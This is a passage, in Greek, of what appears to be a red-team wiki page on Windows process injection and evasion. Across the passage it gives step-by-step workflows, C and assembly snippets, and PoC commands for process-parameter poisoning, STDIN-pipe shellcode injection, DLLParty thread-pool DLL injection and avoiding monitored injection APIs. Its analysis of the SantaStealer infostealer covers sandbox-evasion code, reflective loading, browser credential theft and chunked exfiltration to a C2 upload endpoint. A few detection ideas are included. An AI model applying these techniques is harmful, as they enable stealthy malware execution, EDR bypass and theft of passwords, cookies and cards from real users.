- Το `lpCommandLine` πρέπει να δείχνει σε **εγγράψιμη μνήμη** για το `CreateProcessW` και περιορίζεται σε **32.767 χαρακτήρες Unicode** , συμπεριλαμβανομένου του μηδενικού τερματιστή.
- Το `lpEnvironment` πρέπει να είναι ένα μπλοκ περιβάλλοντος Unicode με διαδοχικές συμβολοσειρές `NAME=VALUE\0`, το οποίο τερματίζεται με ένα επιπλέον `\0`.
- Το `lpReserved` είναι επίσημα δεσμευμένο, επομένως η αντιστοίχιση `ShellInfo` πρέπει να αντιμετωπίζεται ως λεπτομέρεια υλοποίησης και όχι ως σταθερή, τεκμηριωμένη σύμβαση.

Έτσι, η συνηθισμένη δημιουργία διεργασίας μετατρέπεται σε **πρωτόγονο μεταφοράς ωφέλιμου φορτίου**. Ο χειριστής δημιουργεί τη θυγατρική διεργασία με δεδομένα εκκίνησης που ελέγχονται από τον εισβολέα και αφήνει τα Windows να εκτελέσουν την αντιγραφή μεταξύ διεργασιών.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Ροή απομακρυσμένης αναζήτησης χωρίς API απομακρυσμένης εγγραφής

Αφού δημιουργηθεί η θυγατρική διεργασία, εντοπίστε το αντιγραμμένο buffer με πρωτογενείς λειτουργίες **μόνο για ανάγνωση** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → λήψη του `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Ανάγνωση του απομακρυσμένου `PEB`
3. Ακολουθήστε το `PEB.ProcessParameters`
4. Ανάγνωση του `RTL_USER_PROCESS_PARAMETERS`
5. Χρησιμοποιήστε τον επιλεγμένο δείκτη:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Ελάχιστη ροή:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Εκτέλεση του αντιγραμμένου buffer παραμέτρων

Η αντιγραμμένη περιοχή παραμέτρων είναι συνήθως `RW`, όχι εκτελέσιμη. Μια συνηθισμένη ακολουθία P3 είναι:

1. Δημιουργήστε κανονικά τη διεργασία (όχι σε αναστολή)
2. Κάντε εκτελέσιμη την επιλεγμένη σελίδα παραμέτρων με `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Επαναχρησιμοποιήστε τη λαβή του κύριου νήματος που έχει ήδη επιστραφεί στο `PROCESS_INFORMATION`
4. Ανακατευθύνετε την εκτέλεση με `NtSetContextThread` (`CONTEXT_CONTROL`, αντικατάσταση του `RIP`)

Σε αντίθεση με τις κλασικές ροές εργασίας παραβίασης νήματος, αυτό **δεν απαιτεί** `SuspendThread` / `ResumeThread`· το περιβάλλον εκτέλεσης μπορεί να αλλάξει απευθείας μέσω της λαβής του κύριου νήματος που επιστράφηκε.

Έτσι αποφεύγονται αρκετά API που παρακολουθούνται συχνά για ενέργειες έγχυσης:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- συχνά και τα `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Περιορισμός μηδενικών byte και σταδιακό shellcode

Και οι τρεις φορείς μεταφοράς είναι **συμβολοσειρές ή δεδομένα τύπου συμβολοσειράς**, επομένως ένα ακατέργαστο ωφέλιμο φορτίο που περιέχει `0x00` αποκόπτεται κατά τη μεταφορά. Μια πρακτική λύση είναι ένα **πρώτο στάδιο χωρίς μηδενικά byte** , το οποίο ανασυνθέτει σταθερές κατά τον χρόνο εκτέλεσης και στη συνέχεια φορτώνει ένα αυθαίρετο δεύτερο στάδιο.

Ένα απλό μοτίβο είναι η σύνθεση σταθερών με βάση το XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Έτσι, το πρώτο στάδιο μπορεί να δημιουργήσει συμβολοσειρές στη στοίβα, ορίσματα API, διαδρομές DLL ή έναν φορτωτή shellcode δεύτερου σταδίου, χωρίς να ενσωματώσει μηδενικά byte στην παράμετρο που μεταφέρεται.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Κλήσεις API με βάση τη στοίβα από το πρώτο στάδιο

Όταν το πρώτο στάδιο πρέπει να καλέσει API όπως το `LoadLibraryA`, μπορεί να:

- τοποθετήσει τη συμβολοσειρά/το buffer στη στοίβα της διεργασίας-στόχου
- δεσμεύσει τον **χώρο σκίασης x64 των 32 byte**
- ορίσει τα `RCX`, `RDX`, `R8`, `R9` σε σταθερές τιμές ή σε δείκτες σχετικούς με το `RSP`
- διατηρήσει το `RSP` **ευθυγραμμισμένο στα 16 byte** πριν από την κλήση

Έπειτα, ένα δεύτερο στάδιο μπορεί να αντιγραφεί από τη στοίβα σε μια εκχώρηση `PAGE_READWRITE`, να αλλάξει σε `PAGE_EXECUTE_READ` με το `VirtualProtect` και να γίνει άλμα σε αυτό, αποφεύγοντας την άμεση εκχώρηση RWX.

### <span class="translation-source-anchor" id="detection-ideas"></span>Ιδέες για ανίχνευση

Ευκαιρίες ανίχνευσης που αναφέρουν οι συγγραφείς:

- το `VirtualProtectEx` / `NtProtectVirtualMemory` καθιστά **εκτελέσιμες τις σελίδες παραμέτρων διεργασίας**
- ακολουθείται αυτή η αλλαγή προστασίας από `SetThreadContext` / `NtSetContextThread`
- απομακρυσμένες αναγνώσεις του `PEB` και, στη συνέχεια, του `RTL_USER_PROCESS_PARAMETERS`
- ασυνήθιστα μεγάλες τιμές ή τιμές υψηλής εντροπίας για τα `lpCommandLine`, `lpEnvironment` ή `STARTUPINFO.lpReserved` κατά τη δημιουργία διεργασίας

### <span class="translation-source-anchor" id="notes"></span>Σημειώσεις

- Το P3 είναι ένα **τέχνασμα μεταφοράς μεταξύ διεργασιών**, όχι από μόνο του μια πλήρης primitive εκτέλεσης: η αντιγραμμένη παράμετρος εξακολουθεί να απαιτεί αλλαγή των δικαιωμάτων σε εκτέλεση και έναν τρόπο ανακατεύθυνσης της εκτέλεσης.
- Οι συγγραφείς εξέτασαν το `RtlCreateProcessReflection` / Dirty Vanity, αλλά το απέρριψαν επειδή εσωτερικά καταλήγει σε ύποπτες primitives, όπως τα `NtWriteVirtualMemory` και `NtCreateThreadEx`.

Για παράδοση payload σε μια **υπάρχουσα** διεργασία Windows μέσω περιγραφών νημάτων, και στη συνέχεια παραβίαση της διεύθυνσης επιστροφής ενός νήματος που αναμένει, δείτε το [Κλήση μέσω ονόματος νήματος και παραβίαση νήματος σε αναμονή](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Έγχυση μέσω σωλήνα STDIN κονσόλας

Μπορεί επίσης να χρησιμοποιηθεί μια διαδραστική θυγατρική διεργασία κονσόλας ως **primitive μεταφοράς payload**. Ο injector ανακατευθύνει την τυπική είσοδο της θυγατρικής διεργασίας σε έναν σωλήνα και στέλνει έναν δείκτη ακολουθούμενο από shellcode. Αφού το πρόγραμμα κονσόλας διαβάσει τα δεδομένα στη δική του ιδιωτική μνήμη, ο injector εντοπίζει αυτό το buffer, το καθιστά εκτελέσιμο και ανακατευθύνει ένα νήμα της θυγατρικής διεργασίας σε αυτό. Έτσι αποφεύγονται τα `VirtualAllocEx` και `WriteProcessMemory`, αλλά εξακολουθεί να πρόκειται για έγχυση διεργασίας και όχι για γενική παράκαμψη του EDR.<sup>[[41]](#references)</sup>

Παρά την περιγραφή «επώνυμος σωλήνας», η υλοποίηση αναφοράς καλεί το `CreatePipe`, το οποίο δημιουργεί έναν **ανώνυμο σωλήνα**. Τα Windows υλοποιούν εσωτερικά τους ανώνυμους σωλήνες με μοναδικά επώνυμα αντικείμενα σωλήνων, αλλά το PoC ούτε επιλέγει μια διαδρομή `\\.\pipe\<name>` ούτε καλεί το `CreateNamedPipe`. Δημιουργεί κληρονομήσιμες λαβές με έναν προεπιλεγμένο περιγραφέα ασφαλείας, τοποθετεί τη λαβή ανάγνωσης στο `STARTUPINFO.hStdInput`, ορίζει το `STARTF_USESTDHANDLES` και εκκινεί μια νέα θυγατρική διεργασία με ενεργοποιημένη την κληρονόμηση λαβών. Επομένως, αυτό το PoC εκκινεί το παρεχόμενο εκτελέσιμο κονσόλας· δεν συνδέει τον αγωγό του σε μια υπάρχουσα διεργασία.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Ροή εργασιών αναφοράς

Η υλοποίηση χρησιμοποιεί την ακόλουθη ακολουθία:<sup>[[41]](#references)</sup>

1. Δημιουργήστε ζεύγη ανώνυμων αγωγών για τα `STDIN` και `STDOUT` της θυγατρικής διεργασίας. Απενεργοποιήστε την κληρονόμηση για τις δύο λαβές της γονικής πλευράς και κλείστε τα αντίγραφα της θυγατρικής πλευράς στη γονική διεργασία μετά τη δημιουργία της διεργασίας.
2. Εκκινήστε ένα διαδραστικό εκτελέσιμο, όπως το `netsh.exe` ή το `nslookup.exe`, με το `CREATE_NEW_CONSOLE`. Η θυγατρική διεργασία κληρονομεί τις ανακατευθυνόμενες τυπικές λαβές.
3. Στείλτε ολόκληρο τον δυαδικό πίνακα `rawData` με τη `WriteFile`, μέσω της λαβής `STDIN` της γονικής πλευράς. Το πρόγραμμα κονσόλας καταναλώνει τα byte και διατηρεί ένα αντίγραφο σε μία από τις ιδιωτικές δεσμευμένες περιοχές μνήμης του.
4. Περιηγηθείτε στον χώρο διευθύνσεων της θυγατρικής διεργασίας με τη `VirtualQueryEx`, διαβάστε τις υποψήφιες περιοχές `MEM_PRIVATE` με τη `ReadProcessMemory` και αναζητήστε τον δείκτη στην αρχή του `rawData`.
5. Αλλάξτε τα δικαιώματα του εντοπισμένου buffer σε `PAGE_EXECUTE_READWRITE` με τη `VirtualProtectEx`.
6. Εντοπίστε το κύριο νήμα, αναστείλετέ το, ορίστε το `RIP` σε `found_address + 0x19` με τη `NtSetContextThread` και συνεχίστε την εκτέλεσή του.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Η παρεχόμενη υλοποίηση είναι ειδική για x64: τροποποιεί το `CONTEXT.Rip`, ενώ το ενσωματωμένο payload είναι shellcode x64. Το `rawData` αρχίζει με έναν δείκτη 25 byte, επομένως τα εκτελέσιμα byte ξεκινούν στη δεκαεξαδική μετατόπιση `0x19`. Κατά την αντικατάσταση του payload, διατηρήστε αυτήν τη διάταξη ή ενημερώστε από κοινού τον δείκτη, το διάνυσμα αναζήτησης, το μέγεθος του πίνακα και τη μετατόπιση εκτέλεσης. Τα σχόλια του πηγαίου κώδικα αναφέρουν επίσης τα `0x0A`, `0x0D` και `0x1A` ως μη αποδεκτούς χαρακτήρες. Αυτή η ροή εργασιών δεν τροποποιεί το διακριτικό ή τα προνόμια της θυγατρικής διεργασίας.<sup>[[41]](#references)</sup>

Για μικρά εγγενή βοηθητικά προγράμματα και μοτίβα μεταγλώττισης payload, δείτε το [Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Έγχυση DLL μέσω callback thread pool χωρίς shellcode (DLLParty)

Το DLLParty προσαρμόζει την έγχυση μέσω thread pool τύπου PoolParty, ώστε ένα υπάρχον worker του στόχου να καλέσει τη `LoadLibraryA`, αντί να εκτελέσει ένα εισαγόμενο stub callback. Ο μηχανισμός dispatch είναι ένα completion `TP_DIRECT` που τίθεται σε ουρά στην port ολοκλήρωσης I/O του pool του στόχου. Αυτό δεν παρακάμπτει τα δικαιώματα διεργασίας: το PoC καλεί τη `OpenProcess(PROCESS_ALL_ACCESS)` και απαιτεί μνήμη στόχου με δυνατότητα ανάγνωσης/εγγραφής, καθώς και λαβές worker-factory και port ολοκλήρωσης που μπορούν να αντιγραφούν.<sup>[[46]](#references)[[47]](#references)</sup>

Στα Windows x64, το worker περνά έναν δείκτη προς το `TP_CALLBACK_INSTANCE` που βρίσκεται στη στοίβα του, μέσω του `RCX`, του πρώτου ορίσματος του callback. Η `LoadLibraryA` ερμηνεύει αυτόν τον ίδιο δείκτη ως `LPCSTR`. Στη διαδρομή που δοκιμάστηκε, το `TppWorkerThread` σχηματίζει τον δείκτη στη διεύθυνση `RSP+0x178`, ενώ η πρώτη συνήθης εγγραφή του σε αυτό το αντικείμενο γίνεται στη διεύθυνση `RSP+0x1d0`. Επομένως, μια διαδρομή DLL με χαρακτήρα null στο τέλος, που χωρά στο πρόθεμα των 0x58 byte, μπορεί να τοποθετηθεί στην αρχή του instance χωρίς να αντικατασταθεί πριν από το dispatch. Αυτή είναι μια παρατήρηση ειδική για τη συγκεκριμένη έκδοση build, όχι εγγύηση τεκμηριωμένης ABI των Windows.<sup>[[46]](#references)[[47]](#references)</sup>

Η ροή εργασιών αναφοράς είναι η εξής:<sup>[[46]](#references)[[47]](#references)</sup>

1. Απαριθμήστε τις λαβές της διεργασίας-στόχου με τη `NtQuerySystemInformation(SystemHandleInformation)` και εντοπίστε το `TpWorkerFactory` εξετάζοντας τους τύπους αντικειμένων. Αντιγράψτε μια λαβή worker-factory και υποβάλετε ερώτημα για το `WorkerFactoryBasicInformation`· το `StartParameter` παρέχει το απομακρυσμένο `TP_POOL`. Παραλείψτε τα factory όπου ισχύει `TotalWorkerCount == 0`.
2. Διαβάστε το `TP_POOL.CompletionPort` και περιηγηθείτε στην ιδιωτική λίστα εργατών του pool. Στην έκδοση Windows 10 19045 x64 που δοκιμάστηκε (`ntdll.dll 10.0.19041.4842`), η κεφαλή της βρίσκεται στη διεύθυνση `pool+0x60`· κάθε σύνδεσμος στη διεύθυνση `worker+0x10`, επομένως η θέση της callback instance στη διεύθυνση `worker+0x38` ισούται με `link+0x28`. Το PoC ελέγχει την ευθυγράμμιση των δεικτών, την αμοιβαιότητα των συνδέσμων, την ιδιοκτησία του pool, μη μηδενικά αναγνωριστικά νημάτων, επαναλαμβανόμενους κόμβους και μια σταθερή κεφαλή λίστας.
3. Γράψτε τη διαδρομή του DLL στη θέση **κάθε** ανακτημένου worker, επειδή οποιοσδήποτε worker μπορεί να καταναλώσει την καταχώριση ολοκλήρωσης στην ουρά. Τοποθετήστε ένα `TP_DIRECT` με `Callback = LoadLibraryA` σε εγγράψιμη μνήμη του στόχου. Το PoC χρησιμοποιεί τη θέση `last_slot-0x500` σε στοίβα worker αντί για `VirtualAllocEx`· αυτή η μετατόπιση είναι πειραματική και δεν πρέπει να συγκρούεται με ενεργά δεδομένα της στοίβας.
4. Αντιγράψτε τη λαβή της θύρας ολοκλήρωσης του στόχου και καλέστε `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Η διεύθυνση του απομακρυσμένου `TP_DIRECT` είναι το κλειδί ολοκλήρωσης. Ένας υπάρχων worker καλεί τότε το `LoadLibraryA` χρησιμοποιώντας τον δείκτη callback instance που έχει αντικατασταθεί, φορτώνοντας ένα DLL στο οποίο έχει ήδη πρόσβαση ο στόχος.

Το PoC δέχεται ένα PID στόχου (`DLLParty.exe <target_pid>`) και χρησιμοποιεί μια σταθερά κωδικοποιημένη διαδρομή DLL στο `DLLParty.cpp`· ορίστε μια διαδρομή προσβάσιμη στον στόχο πριν από τη μεταγλώττιση ενός εκτελέσιμου x64. Χρησιμοποιεί επίσης τη διεύθυνση `LoadLibraryA` της δικής του διεργασίας ως απομακρυσμένη callback, επομένως προϋποθέτει ότι αυτή η διεύθυνση είναι έγκυρη στον στόχο. Ο κώδικας δεν ελέγχει αν το μήκος της διαδρομής υπερβαίνει το πρόθεμα των 0x58 byte ούτε αν η περιήγηση των worker εντόπισε κάποια θέση πριν από την πρόσβαση στο τελευταίο στοιχείο. Επαληθεύστε ξανά τις ιδιωτικές μετατοπίσεις, τη διάταξη της στοίβας και τον εγγράψιμο χώρο για την έκδοση του στόχου. Η παράλειψη των `CreateRemoteThreadEx`, shellcode και `VirtualAllocEx` δεν εξαλείφει τις εγγραφές μεταξύ διεργασιών ούτε την τηλεμετρία φόρτωσης DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Τεχνικές του SantaStealer για αποφυγή εντοπισμού χωρίς αρχεία και κλοπή διαπιστευτηρίων

Το SantaStealer (γνωστό και ως BluelineStealer) δείχνει πώς τα σύγχρονα infostealer συνδυάζουν την παράκαμψη antivirus, την αποφυγή ανάλυσης και την πρόσβαση σε διαπιστευτήρια σε μία ενιαία ροή εργασίας.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Έλεγχος διάταξης πληκτρολογίου και καθυστέρηση σε sandbox

- Μια σημαία ρύθμισης (`anti_cis`) απαριθμεί τις εγκατεστημένες διατάξεις πληκτρολογίου μέσω του `GetKeyboardLayoutList`. Αν εντοπιστεί κυριλλική διάταξη, το δείγμα δημιουργεί ένα κενό αρχείο-δείκτη `CIS` και τερματίζεται πριν από την εκτέλεση των stealer, διασφαλίζοντας ότι δεν εκτελείται ποτέ σε εξαιρούμενες τοπικές ρυθμίσεις, ενώ αφήνει ένα τεκμήριο για αναζήτηση.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Πολυεπίπεδη λογική `check_antivm`

- Η παραλλαγή A διατρέχει τη λίστα διεργασιών, κατακερματίζει κάθε όνομα με ένα προσαρμοσμένο κυλιόμενο άθροισμα ελέγχου και το συγκρίνει με ενσωματωμένες λίστες αποκλεισμού για προγράμματα εντοπισμού σφαλμάτων/sandbox· επαναλαμβάνει τον υπολογισμό για το όνομα του υπολογιστή και ελέγχει καταλόγους εργασίας όπως το `C:\analysis`.
- Η παραλλαγή B ελέγχει ιδιότητες συστήματος (ελάχιστο όριο πλήθους διεργασιών, πρόσφατος χρόνος λειτουργίας), καλεί το `OpenServiceA("VBoxGuest")` για να εντοπίσει τα πρόσθετα του VirtualBox και εκτελεί ελέγχους χρονισμού κατά τη διάρκεια αναστολών, ώστε να εντοπίσει τη βηματική εκτέλεση. Κάθε εύρημα ακυρώνει την εκτέλεση πριν από την εκκίνηση των μονάδων.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Βοηθητικό στοιχείο χωρίς αρχεία + διπλή ανακλαστική φόρτωση ChaCha20

- Το κύριο DLL/EXE ενσωματώνει ένα βοηθητικό στοιχείο διαπιστευτηρίων Chromium, το οποίο είτε αποθηκεύεται στον δίσκο είτε αντιστοιχίζεται χειροκίνητα στη μνήμη· στη λειτουργία χωρίς αρχεία, επιλύει μόνο του τις εισαγωγές και τις επανατοποθετήσεις, ώστε να μην εγγράφονται τεχνουργήματα του βοηθητικού στοιχείου.
- Αυτό το βοηθητικό στοιχείο αποθηκεύει ένα DLL δεύτερου σταδίου κρυπτογραφημένο δύο φορές με ChaCha20 (δύο κλειδιά των 32 byte και δύο nonce των 12 byte). Μετά και τα δύο περάσματα, φορτώνει ανακλαστικά το blob (χωρίς `LoadLibrary`) και καλεί τις εξαγωγές `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, οι οποίες προέρχονται από το [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Οι ρουτίνες ChromElevator χρησιμοποιούν ανακλαστική απόκρυψη διεργασίας μέσω άμεσων κλήσεων συστήματος για να εισαχθούν σε ένα ενεργό πρόγραμμα περιήγησης Chromium, να κληρονομήσουν κλειδιά AppBound Encryption και να αποκρυπτογραφήσουν απευθείας από βάσεις δεδομένων SQLite κωδικούς πρόσβασης/cookies/πιστωτικές κάρτες, παρά τις ενισχύσεις ασφαλείας του ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Αρθρωτή συλλογή στη μνήμη και εξαγωγή μέσω HTTP σε τμήματα

- Η `create_memory_based_log` διατρέχει έναν καθολικό πίνακα δεικτών συναρτήσεων `memory_generators` και δημιουργεί ένα νήμα για κάθε ενεργοποιημένη μονάδα (Telegram, Discord, Steam, στιγμιότυπα οθόνης, έγγραφα, επεκτάσεις προγράμματος περιήγησης κ.λπ.). Κάθε νήμα γράφει τα αποτελέσματα σε κοινόχρηστες προσωρινές μνήμες και αναφέρει τον αριθμό των αρχείων του μετά από περίοδο αναμονής περίπου 45 δευτερολέπτων για τη συνένωση των νημάτων.
- Μόλις ολοκληρωθεί η διαδικασία, όλα συμπιέζονται με τη στατικά συνδεδεμένη βιβλιοθήκη `miniz` ως `%TEMP%\\Log.zip`. Στη συνέχεια, το `ThreadPayload1` περιμένει 15 δευτερόλεπτα και μεταδίδει το αρχείο σε τμήματα των 10 MB μέσω HTTP POST στο `http://<C2>:6767/upload`, πλαστογραφώντας ένα όριο `multipart/form-data` προγράμματος περιήγησης (`----WebKitFormBoundary***`). Κάθε τμήμα προσθέτει `User-Agent: upload`, `auth: <build_id>`, προαιρετικά `w: <campaign_tag>`, ενώ στο τελευταίο τμήμα προστίθεται `complete: true`, ώστε ο διακομιστής C2 να γνωρίζει ότι ολοκληρώθηκε η επανασύνθεση.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Προηγμένες τεχνικές αποφυγής εντοπισμού: ακριβής αντικατάσταση μονάδων](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – ιστολόγιο](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Στοίβες κλήσεων: τέλος στα δωρεάν περάσματα για κακόβουλο λογισμικό](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – τεκμηρίωση](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – δείγμα](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – δείγμα](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – πλαστογράφηση στοίβας κλήσεων PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Νέα αλυσίδα μόλυνσης και συσκότιση βασισμένη στο ConfuserEx για το DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Πρέπει να εμπιστεύεστε το zero trust σας; Παράκαμψη των ελέγχων κατάστασης συσκευής του Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Πριν από το ToolShell: Εξερεύνηση των προηγούμενων επιχειρήσεων ransomware του Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Κατάχρηση προωθημένων εξαγωγών](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Απογραφή προωθημένων εξαγωγών των Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Σειρά αναζήτησης βιβλιοθηκών δυναμικής σύνδεσης](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Ασφάλεια διεργασιών και δικαιώματα πρόσβασης](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Αναφορά EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Παρακολούθηση διεργασιών](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Εκκινητής CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Αντιμετώπιση των EDR με την υποστήριξη του Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Διάρρηξη του προστατευτικού κελύφους του Windows Defender με την τεχνική ανακατεύθυνσης φακέλων](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – αναφορά εντολής mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Πίσω από την καθαρή κουρτίνα: από το RAT στον builder και στον προγραμματιστή](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – Ο SantaStealer έρχεται στην πόλη: ένα νέο, φιλόδοξο infostealer](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Αποκρυπτογράφηση κρυπτογράφησης Chrome App-Bound](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: Αντιμετώπιση κακόβουλου λογισμικού Node.js με ιχνηλάτηση API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Η Ωραία Κοιμωμένη: Βάζοντας το Adaptix για ύπνο με το Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Δηλητηρίαση παραμέτρων διεργασίας](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Κυβερνοάμυνα – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Η Ωραία Κοιμωμένη II: CFG, CET και παραποίηση στοίβας](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Απόκρυψη ύπνου Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Απόκρυψη του Dotnet Etw](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Κατάχρηση του Chrome Remote Desktop σε επιχειρήσεις Red Team: ένας πρακτικός οδηγός](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Μετατροπή του προγράμματος οδήγησης αποκατάστασης του Defender σε primitive λειτουργιών πυρήνα](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Αποτύπωση-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Συνοδευτικός κώδικας της MDSec για τη Function Peekaboo](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: Δημιουργία συναρτήσεων αυτοαπόκρυψης με χρήση LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn – VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - πηγαίος κώδικας του InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - Συνάρτηση CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Δημιουργία θυγατρικής διεργασίας με ανακατευθυνόμενη είσοδο και έξοδο](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: Αναδημιουργία εργαλείων C# με το WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Μεταγλώττιση έργων C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Απόδειξη ιδέας και πηγαίος κώδικας του DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Κατάχρηση των εσωτερικών λειτουργιών του χώρου νημάτων για έγχυση DLL χωρίς shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Σύνολο δεδομένων αξιολόγησης EMBER2024 και εργαλεία thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Χρήση του EMBER2024 για την αξιολόγηση εμφυτευμάτων red team](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Παράκαμψη ανιχνεύσεων που βασίζονται στη μηχανική μάθηση](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – Πλαίσιο φόρτωσης .NET βασισμένο σε XAML, NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – Απαρίθμηση AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
